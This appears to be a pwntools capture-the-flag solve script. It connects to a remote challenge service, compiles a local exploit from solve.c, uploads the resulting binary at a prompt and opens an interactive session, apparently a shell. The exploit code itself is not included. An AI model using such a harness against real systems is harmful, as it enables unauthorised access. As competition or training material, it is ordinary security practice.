from pwn import *

CMD = ""

args.REMOTE = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")
sb = lambda x: str(x).encode()

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    r = remote(CMD.split()[-2], int(CMD.split()[-1]), ssl=("--ssl" in CMD))
        
def main():
    conn()

    os.system("rm a.out")
    os.system("gcc -O2 solve.c -pthread")

    with open("a.out", "rb") as f:
        expl = f.read()
    
    sla(b"bytes: ", sb(len(expl)))
    sla(b"ELF : ", expl)

    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
